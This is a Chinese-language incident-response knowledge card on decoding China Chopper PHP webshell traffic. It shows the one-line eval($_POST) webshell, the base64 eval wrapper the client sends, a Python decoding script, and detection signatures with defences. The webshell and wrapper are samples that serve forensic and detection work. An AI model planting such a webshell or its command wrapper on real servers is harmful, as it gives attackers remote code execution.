---
id: defense-forensics-chopper-php-webshell-eval-base64-traffic
title: 中国菜刀 PHP 一句话木马流量解析：密码参数内的 @eval %01 包装、base64_decode($_POST[随机参数]) 与 ->| |<- 回显标记
type: scenario
domain: defense
path: defense/forensics
technique: chopper-php-webshell-eval-base64-traffic-decode
tags:
- forensics
- traffic-analysis
- webshell
- chopper
- php
- base64
- eval
- incident-response
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V924
  verified_at: '2026-11-17T20:28:43+08:00'
  notes: 已对照原文与32张图核对：请求 Sp4ar=%40eval%01%28base64_decode%28%24_POST%5Bz0%5D%29%29%3B + z0 base64、解码后 @ini_set/echo(->|)/echo(|<-)/die 与原文第45-68行一致；img05 响应实拍 PHP/5.3.29 下 eval 报 Unexpected character (ASCII=1) warning 后仍输出 ->| 加目录列表，佐证 %01 行为；img04 为菜刀文件管理、img01-03 为连接配置。dedup 对既有菜刀 ASPX 卡为 likely_duplicate，但该卡为 PHP/Apache 的 eval %01 + base64_decode([z0]) + ->| |<- 结构，ASPX 卡为 IIS JScript + Request.Item[].substr(2)+GBK，场景不同，append_scenario 理由成立；与蚁剑 1=/asoutput 卡亦不同。核对时已修正 PoC 最小还原脚本：原写法先整体 unquote 再 parse_qs 会把 base64 的 +（原流量 %2B）当空格破坏解码，已改为先 parse_qs 原始请求体、仅对 unquote 文本做正则定位。未验证点：最小脚本未用真实 pcap 复跑；工具版本与 %01 对高版本 PHP 的行为为原文经验结论。
url: /docs/defense/forensics/defense-forensics-chopper-php-webshell-eval-base64-traffic/
draft: false
kb_aliases:
- 菜刀 PHP 流量
- Chopper 一句话木马流量
- eval 后 %01
- ->| |<- 回显
- base64_decode 参数木马
- 中国菜刀 PHP 流量分析
---

## 一句话结论

当发往同一 `.php` 的 POST 流量中，表单键是连接密码（如 `Sp4ar`）、值形如 `@eval%01(base64_decode($_POST[<随机名>]))`，同时携带一个 base64 大参数字段，且响应被 `->|` 与 `|<-` 包裹时，基本可判定为中国菜刀（Chopper）类 PHP 一句话木马；把请求体 URL 解码后取该随机参数做 base64 解码，即可还原攻击者执行的 PHP 代码，响应去掉首尾标记即目录/命令输出。

## 原理

- **服务端形态**：菜刀 PHP 马通常为 `<?php eval($_POST["<密码>"]);?>`，连接密码即表单参数名，参数值是一段由客户端生成的 PHP 包装代码，直接进入 `eval` 执行。
- **`eval` 后的 `%01`**：原始流量里 `eval` 与 `(` 之间夹了一个 `%01`（SOH 控制字符）。低版本 PHP 遇到该字符会抛 warning 后仍正常执行，高版本 PHP 则直接报错——因此出现这种流量也侧面说明目标 PHP 版本较旧。
- **外层只负责解码执行**：包装代码形如 `@eval%01(base64_decode($_POST[<随机名>]));`，真正的业务代码以 base64 放在第二个参数里。解码后的标准代码会先 `@ini_set("display_errors","0")`、`@set_time_limit(0)`，再 `echo("->|")`、执行取路径/系统/目录等操作、最后 `echo("|<-"); die();`。
- **回显标记的用途**：`->|` 与 `|<-` 让客户端把真实输出从 HTML/错误信息中切出来；因此响应体常表现为“标记 + 制表符分隔的路径、系统信息或命令输出 + 标记”，而不是正常页面。
- **检测的可乘点**：外层 `eval`、`base64_decode` 与 `->|` 标记都是工具固定结构，且密码参数名可被任意替换、UA 可伪装，但包装代码与 base64 参数的关系难以完全消除；静态文件侧则保留 `eval($_POST[...])` 形态。
- **为什么还值得记录**：这类明文（URL 编码）流量不需要任何密钥即可完整还原，是应急响应中成本最低、最确定的入口之一；同时注意其与蚁剑默认编码器（`1=@ini_set...` 参数结构、`asoutput` 分段标记）在参数命名与标记上不同，不能混判。

## 触发条件

- 已获取存在 WebShell 交互的 pcap、WAF/反代日志或 Burp 历史，且流量未被 TLS 加密或已解密。
- 目标为 PHP 站点，攻击者使用中国菜刀（或其兼容客户端）连接一句话木马。
- 马文件使用 `eval($_POST[密码])` 加外层 base64 包装（菜刀默认行为）；若马被魔改过，需按实际代码调整。

## 利用步骤

1. 在流量中筛出对同一 `.php` 的连续 POST（`Content-Type: application/x-www-form-urlencoded`），观察表单结构。
2. 对请求体做一次 URL 解码，定位形如 `@eval%01(base64_decode($_POST[<随机名>]))` 的值；其表单键即连接密码。
3. 在同表单中找到该随机名参数，取值为 base64，解码得到攻击者的 PHP 代码（目录列举、文件管理、系统信息、命令执行插件等）。
4. 对响应体按 `->|` / `|<-` 切分，中间部分即执行结果；按时间顺序重建攻击者操作序列。
5. 到服务器上定位对应 `.php` 文件，读取源码确认密码与包装方式，并与流量互相印证；样本留档。

## PoC

请求体（URL 解码后的结构，密码参数名为示例）：

```text
<密码>=@eval\x01(base64_decode($_POST[z0]));
z0=QGluaV9zZXQoImRpc3BsYXlfZXJyb3JzIiwiMCIpO0BzZXRfdGltZV9saW1pdCgwKTt...（base64 PHP 代码）
```

解码 z0 后为菜刀标准代码：`@ini_set("display_errors","0");@set_time_limit(0);echo("->|");...;echo("|<-");die();`

最小还原脚本：

```python
import base64, re, urllib.parse

# 先对原始请求体做 parse_qs（它会把 %2B 还原成 base64 的 '+'）；
# 若先整体 unquote 再 parse_qs，'+' 会被当作空格而破坏 base64。
params = urllib.parse.parse_qs(post_body)
body = urllib.parse.unquote(post_body)   # 仅用于定位外层包装代码
m = re.search(r"base64_decode\(\$_POST\[([^\]]+)\]\)", body)
if m:
    name = m.group(1).strip("'\"")
    code = base64.b64decode(params[name][0]).decode("utf-8", "replace")
    print(code)

# 响应侧：切掉 ->| 与 |<- 标记
out = response_body.split("->|", 1)[-1].rsplit("|<-", 1)[0]
print(out)
```

## 变体与关联

- 变体：密码参数名任意；外层包装可再套 base64/自定义函数；响应标记可能被魔改为其它字符串，需以马源码为准。
- 变体：同族 ASPX 流量见 [[defense-forensics-chopper-aspx-webshell-base64-traffic-decode]]（IIS 下的 JScript 包装与 `substr(2)` 前缀 base64）。
- 关联：[[defense-forensics-antsword-encoder-traffic-decode-features]]（蚁剑 PHP 的 `1=` 参数与 `asoutput` 分段标记，结构不同）、[[defense-forensics-behinder-php-webshell-traffic-decrypt]]（加密流量，需密钥）、[[defense-forensics-godzilla-java-webshell-traffic-decode]]（MD5 框架 + AES）。
- 边界：高版本 PHP 下 `%01` 会导致执行失败，此类流量可能对应失败的连接尝试；加密或二次编码的变种不能直接按本卡还原。

## 检测与防御

- 流量检测：对 POST 到 `.php` 的请求匹配 `eval`、`base64_decode($_POST[`、`%01` 控制字符与 `->|`/`|<-` 响应标记；同一 URI 高频 POST 且响应无正常 HTML 结构。
- 文件检测：上传目录/Web 根目录出现 `eval($_POST[...])`、`assert($_POST[...])` 形态的文件；结合访问日志定位写入时间点。
- 防御：上传接口扩展名白名单、上传目录禁止脚本执行；禁用 `eval`/`assert` 等危险函数；WAF 覆盖上述特征；确认入侵后隔离样本、封禁来源并排查同一入口的其他落地文件。
